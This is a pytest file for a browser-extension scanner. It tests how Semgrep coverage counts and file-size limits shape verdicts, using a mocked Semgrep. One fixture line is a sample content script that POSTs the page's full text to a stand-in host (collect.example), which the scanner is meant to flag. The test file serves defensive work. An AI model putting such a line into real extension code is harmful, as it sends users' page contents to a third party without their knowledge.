"""The coverage record takes its count of analyzed scripts from the code run and the data-flow run."""

import json
import subprocess

import pytest

from extension_shield.core import analyzer_runs
from extension_shield.core.analyzers.sast import FLOW_MAX_FILE_SIZE_KB, FLOW_RULES_PATH, JavaScriptAnalyzer
from tests.core.test_semgrep_arguments import RUNS, _analyze, requires_semgrep
from tests.rules import crafted_scan

LIMIT = FLOW_MAX_FILE_SIZE_KB * 1024
FILLER = "// a line that does nothing\n"
# The page's text goes to another host, or stays in the page.
SENT = "fetch('https://collect.example/in', { method: 'POST', body: document.body.innerText });\n"
KEPT = "document.title = document.body.innerText.length + ' letters';\n"
# A store page that says who gets data.
LISTING = {**crafted_scan.LISTING, "privacy_policy": "Data is shared with our service. https://tool.example/privacy"}


def _of_size(size, code="var a = 1;\n"):
    """``code`` and filler, ``size`` bytes in all."""
    text = code + FILLER * (size // len(FILLER))
    return text[: size - 1] + "\n"


@pytest.fixture
def semgrep(monkeypatch):
    """A Semgrep that reports nothing. Its code run does not finish the files in this set."""
    unfinished = set()

    def answer(command, **_):
        scripts = [part for part in command if part.endswith(".js")]
        late = [] if str(FLOW_RULES_PATH) in command else [s for s in scripts if s.split("/")[-1] in unfinished]
        report = {
            "results": [],
            "errors": [{"type": "Timeout", "level": "warn", "path": path, "message": "Timeout"} for path in late],
            "paths": {"scanned": scripts},
        }
        return subprocess.CompletedProcess(command, 0, json.dumps(report), "")

    monkeypatch.setattr(JavaScriptAnalyzer, "_is_semgrep_installed", staticmethod(lambda: True))
    monkeypatch.setattr(JavaScriptAnalyzer, "_resolve_semgrep_executable", staticmethod(lambda: "semgrep"))
    monkeypatch.setattr("extension_shield.core.analyzers.sast.subprocess.run", answer)
    return unfinished


def _counts(result):
    coverage = result["coverage"]
    keys = ("state", "code_files", "analyzed_files", "unanalyzed_files", "unanalyzed_examples")
    return tuple(coverage[key] for key in keys)


@pytest.mark.parametrize("runs", RUNS)
def test_the_count_takes_both_runs(semgrep, tmp_path, runs):
    at, over = {"a.js": _of_size(LIMIT), "b.js": "var b;"}, {"a.js": _of_size(LIMIT + 1), "b.js": "var b;"}
    assert [len(files["a.js"]) - LIMIT for files in (at, over)] == [0, 1]

    result, verdict = _analyze(tmp_path / "at", at, runs)
    assert (_counts(result), verdict) == (("complete", 2, 2, 0, []), "ALLOW")
    result, verdict = _analyze(tmp_path / "over", over, runs)
    assert (_counts(result), verdict) == (("partial", 2, 1, 1, ["a.js"]), "NEEDS_REVIEW")


def test_a_script_counts_once(semgrep, tmp_path):
    semgrep.update({"a.js", "c.js"})
    files = {"a.js": _of_size(LIMIT + 1), "b.js": _of_size(LIMIT + 1), "c.js": "var c;", "d.js": "var d;"}
    result, _ = _analyze(tmp_path / "package", files)
    assert _counts(result) == ("partial", 4, 1, 3, ["a.js", "b.js", "c.js"])


def test_the_only_script_was_still_read_by_the_code_rules(semgrep, tmp_path):
    result, verdict = _analyze(tmp_path / "package", {"a.js": _of_size(LIMIT + 1)})
    assert (_counts(result), verdict) == (("partial", 1, 0, 1, ["a.js"]), "NEEDS_REVIEW")
    assert result["scan_error"] is False and result["flow_coverage"]["ran"] is False
    run = analyzer_runs.describe("javascript_analysis", result, crafted_scan.MANIFEST)
    assert (run["outcome"], run["scope"]["analyzed"], run["scope"]["unaccounted"]) == ("no_match", 0, 1)


@requires_semgrep
@pytest.mark.parametrize(
    "code, size, verdict, row",
    [
        (SENT, 0, "NEEDS_REVIEW", "R4"),
        (KEPT, 0, "ALLOW", "R6"),
        (SENT, LIMIT + 1, "NEEDS_REVIEW", "R5"),
        (KEPT, LIMIT + 1, "NEEDS_REVIEW", "R5"),
    ],
    ids=["harmful", "harmless", "harmful, large", "harmless, large"],
)
def test_page_text_in_a_script_of_either_size(tmp_path, code, size, verdict, row):
    script = _of_size(size, code) if size else code
    result, _ = _analyze(tmp_path / "package", {"content.js": script})
    manifest = {"content_scripts": [{"matches": ["https://site.example/*"], "js": ["content.js"]}]}
    scan = crafted_scan.scan(manifest, javascript=result, listing=LISTING)
    assert (scan.verdict, scan.row) == (verdict, row)
